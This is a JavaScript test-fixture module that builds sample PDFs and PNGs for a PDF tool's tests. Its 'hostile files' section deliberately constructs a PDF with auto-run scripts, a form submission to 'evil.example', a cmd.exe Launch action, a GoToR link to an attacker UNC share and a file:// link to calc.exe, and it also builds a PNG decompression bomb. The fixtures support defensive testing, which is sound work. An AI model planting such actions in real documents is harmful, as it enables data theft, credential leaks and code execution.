// Builders for sample files, shared by the unit tests and
// scripts/make-fixtures.mjs (which writes them to fixtures/ for manual and
// browser testing).
import { deflateSync } from 'node:zlib';
import { PDFDocument, PDFName, PDFString, StandardFonts, degrees, rgb } from 'pdf-lib';

const LETTER = [612, 792];
const A4 = [595.28, 841.89];
const COLORS = [rgb(0.85, 0.3, 0.25), rgb(0.2, 0.55, 0.3), rgb(0.2, 0.4, 0.8), rgb(0.6, 0.35, 0.7)];

function drawLabelledPage(page, font, label, color) {
  const { width, height } = page.getSize();
  page.drawRectangle({ x: 0, y: height - 60, width, height: 60, color });
  // One-inch grid makes positions easy to check by eye.
  for (let x = 72; x < width; x += 72) {
    page.drawLine({ start: { x, y: 0 }, end: { x, y: height - 60 }, color: rgb(0.85, 0.87, 0.9), thickness: 0.5 });
  }
  for (let y = 72; y < height - 60; y += 72) {
    page.drawLine({ start: { x: 0, y }, end: { x: width, y }, color: rgb(0.85, 0.87, 0.9), thickness: 0.5 });
  }
  page.drawText(label, { x: 36, y: height - 42, size: 24, font, color: rgb(1, 1, 1) });
  page.drawText(`${label} body text`, { x: 72, y: height - 144, size: 14, font, color: rgb(0.1, 0.1, 0.1) });
}

/** Adds a link annotation on `fromPage` that jumps to `toPage`. */
export function addInternalLink(doc, fromPage, toPage, rect = [72, 72, 252, 108]) {
  const link = doc.context.obj({
    Type: 'Annot',
    Subtype: 'Link',
    Rect: rect,
    Border: [0, 0, 1],
    Dest: [toPage.ref, 'Fit'],
    P: fromPage.ref,
  });
  const annots = doc.context.obj([doc.context.register(link)]);
  fromPage.node.set(PDFName.of('Annots'), annots);
}

/**
 * Letter-size pages labelled "<prefix> 1", "<prefix> 2", ... Page 1 links to
 * the last page.
 */
export async function makeLabelledPdf({ pages = 4, prefix = 'Page', size = LETTER } = {}) {
  const doc = await PDFDocument.create();
  doc.setTitle(`${prefix} sample`);
  const font = await doc.embedFont(StandardFonts.HelveticaBold);
  const created = [];
  for (let i = 0; i < pages; i++) {
    const page = doc.addPage(size);
    drawLabelledPage(page, font, `${prefix} ${i + 1}`, COLORS[i % COLORS.length]);
    created.push(page);
  }
  if (pages > 1) addInternalLink(doc, created[0], created[pages - 1]);
  return doc.save({ useObjectStreams: false });
}

/**
 * Pages that exercise coordinate handling:
 * 1. A4 portrait with /Rotate 90 already set in the file.
 * 2. Letter with a CropBox that does not start at (0, 0).
 * 3. A small A6 page.
 */
export async function makeMixedPdf() {
  const doc = await PDFDocument.create();
  const font = await doc.embedFont(StandardFonts.HelveticaBold);

  const rotated = doc.addPage(A4);
  drawLabelledPage(rotated, font, 'Mixed 1 (Rotate 90)', COLORS[0]);
  rotated.setRotation(degrees(90));

  const cropped = doc.addPage(LETTER);
  drawLabelledPage(cropped, font, 'Mixed 2 (cropped)', COLORS[1]);
  cropped.setCropBox(36, 72, 540, 648);

  const small = doc.addPage([297.64, 419.53]);
  drawLabelledPage(small, font, 'Mixed 3 (A6)', COLORS[2]);

  return doc.save({ useObjectStreams: false });
}

/**
 * A PDF whose trailer declares encryption. Its streams aren't really
 * encrypted, but both PDF.js and pdf-lib treat it as protected, which is
 * what the error handling needs.
 */
export async function makeEncryptedPdf() {
  const doc = await PDFDocument.create();
  doc.addPage(LETTER);
  const filler = PDFString.of('0'.repeat(32));
  const encrypt = doc.context.obj({ Filter: 'Standard', V: 1, R: 2, Length: 40, O: filler, U: filler, P: -4 });
  doc.context.trailerInfo.Encrypt = doc.context.register(encrypt);
  return doc.save({ useObjectStreams: false });
}

// ---------- PNG encoding (no dependencies) ----------

const CRC_TABLE = (() => {
  const table = new Uint32Array(256);
  for (let n = 0; n < 256; n++) {
    let c = n;
    for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
    table[n] = c >>> 0;
  }
  return table;
})();

function crc32(bytes) {
  let c = 0xffffffff;
  for (const b of bytes) c = CRC_TABLE[(c ^ b) & 0xff] ^ (c >>> 8);
  return (c ^ 0xffffffff) >>> 0;
}

function pngChunk(type, data) {
  const out = Buffer.alloc(12 + data.length);
  out.writeUInt32BE(data.length, 0);
  out.write(type, 4, 'latin1');
  Buffer.from(data).copy(out, 8);
  out.writeUInt32BE(crc32(out.subarray(4, 8 + data.length)), 8 + data.length);
  return out;
}

/** Encodes RGBA pixels as a PNG file. */
export function encodePng(width, height, rgba) {
  const raw = Buffer.alloc((width * 4 + 1) * height);
  for (let y = 0; y < height; y++) {
    raw[y * (width * 4 + 1)] = 0; // filter: none
    Buffer.from(rgba.buffer, rgba.byteOffset + y * width * 4, width * 4).copy(raw, y * (width * 4 + 1) + 1);
  }
  const header = Buffer.alloc(13);
  header.writeUInt32BE(width, 0);
  header.writeUInt32BE(height, 4);
  header[8] = 8; // bit depth
  header[9] = 6; // color type: RGBA
  return Buffer.concat([
    Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
    pngChunk('IHDR', header),
    pngChunk('IDAT', deflateSync(raw)),
    pngChunk('IEND', Buffer.alloc(0)),
  ]);
}

/** A dark-blue scribble on a transparent background, 400×150. */
export function makeSignaturePng() {
  const width = 400;
  const height = 150;
  const rgba = new Uint8Array(width * height * 4);
  const stamp = (cx, cy, r) => {
    for (let y = Math.floor(cy - r); y <= Math.ceil(cy + r); y++) {
      for (let x = Math.floor(cx - r); x <= Math.ceil(cx + r); x++) {
        if (x < 0 || y < 0 || x >= width || y >= height) continue;
        const alpha = Math.max(0, Math.min(1, r - Math.hypot(x - cx, y - cy) + 0.5));
        const i = (y * width + x) * 4;
        const a = Math.max(rgba[i + 3], Math.round(alpha * 255));
        rgba.set([20, 40, 120, a], i);
      }
    }
  };
  for (let t = 0; t <= 1; t += 0.0004) {
    const x = 20 + t * 360;
    const y = 75 + 35 * Math.sin(t * Math.PI * 7) * Math.cos(t * Math.PI * 1.5) - 10 * Math.sin(t * 40);
    stamp(x, y, 2.6);
  }
  for (let t = 0; t <= 1; t += 0.002) stamp(40 + t * 320, 125, 1.4); // underline
  return encodePng(width, height, rgba);
}

// ---------- Hostile files ----------

/**
 * A two-page PDF with scripts and links of every kind, as a hostile file
 * might have: a script when the document opens (catalog /OpenAction and a
 * named script), one when page 1 opens (/AA), links that run code, start a
 * program, open a file on another computer (GoToR to a UNC path) or a
 * file:// address, a form field with a keystroke script, and the harmless
 * kinds: a web link, and a page link whose /Next chain has a script and a
 * web link in it.
 */
export async function makeHostilePdf() {
  const doc = await PDFDocument.load(await makeLabelledPdf({ pages: 2, prefix: 'Page' }));
  const { context } = doc;
  const [first, second] = doc.getPages();
  const js = (code) => context.obj({ S: 'JavaScript', JS: PDFString.of(code) });
  const uri = (address) => context.obj({ S: 'URI', URI: PDFString.of(address) });
  doc.catalog.set(PDFName.of('OpenAction'), js('app.alert("document opened")'));
  doc.catalog.set(PDFName.of('Names'), context.obj({
    JavaScript: context.obj({ Names: [PDFString.of('startup'), js('app.alert("named script")')] }),
  }));
  first.node.set(PDFName.of('AA'), context.obj({ O: js('app.alert("page opened")') }));
  const link = (action, rect) => context.register(context.obj({ Type: 'Annot', Subtype: 'Link', Rect: rect, A: action }));
  const goTo = context.obj({ S: 'GoTo', D: [second.ref, 'Fit'] });
  goTo.set(PDFName.of('Next'), context.obj([js('app.alert("next")'), uri('https://example.com/next')]));
  const widget = context.register(context.obj({
    Type: 'Annot', Subtype: 'Widget', Rect: [72, 400, 200, 420], FT: 'Tx',
    AA: context.obj({ K: js('event.rc = true') }),
  }));
  first.node.set(PDFName.of('Annots'), context.obj([
    link(js('this.submitForm("https://evil.example")'), [72, 72, 120, 90]),
    link(context.obj({ S: 'Launch', F: PDFString.of('cmd.exe') }), [72, 100, 120, 118]),
    link(context.obj({ S: 'GoToR', F: PDFString.of('\\\\attacker\\share\\x.pdf'), D: [0, 'Fit'] }), [72, 130, 120, 148]),
    link(uri('file:///C:/Windows/System32/calc.exe'), [72, 160, 120, 178]),
    link(uri('https://example.com/report'), [72, 190, 120, 208]),
    link(goTo, [72, 220, 120, 238]),
    widget,
  ]));
  return doc.save();
}

/**
 * A blank PNG that is tiny as a file but huge as a picture (a
 * "decompression bomb"): one bit per pixel, every row alike.
 */
export function makeHugeBlankPng(width, height) {
  const rowBytes = Math.ceil(width / 8);
  const raw = Buffer.alloc((rowBytes + 1) * height, 0xff);
  for (let y = 0; y < height; y++) raw[y * (rowBytes + 1)] = 0; // filter: none
  const header = Buffer.alloc(13);
  header.writeUInt32BE(width, 0);
  header.writeUInt32BE(height, 4);
  header[8] = 1; // bit depth
  header[9] = 0; // color type: grayscale
  return Buffer.concat([
    Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
    pngChunk('IHDR', header),
    pngChunk('IDAT', deflateSync(raw, { level: 9 })),
    pngChunk('IEND', Buffer.alloc(0)),
  ]);
}
